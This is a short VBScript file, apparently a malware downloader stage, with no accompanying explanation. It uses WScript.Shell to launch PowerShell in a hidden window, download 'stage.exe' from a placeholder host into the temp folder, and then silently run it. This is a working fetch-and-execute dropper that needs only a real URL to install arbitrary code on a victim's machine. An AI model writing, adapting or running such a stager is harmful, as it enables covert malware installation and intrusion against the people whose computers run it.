Set sh = CreateObject("WScript.Shell")
sh.Run "powershell -c (New-Object Net.WebClient).DownloadFile('https://example.invalid/stage.exe','%TEMP%\stage.exe')", 0, True
sh.Run "%TEMP%\stage.exe", 0, False
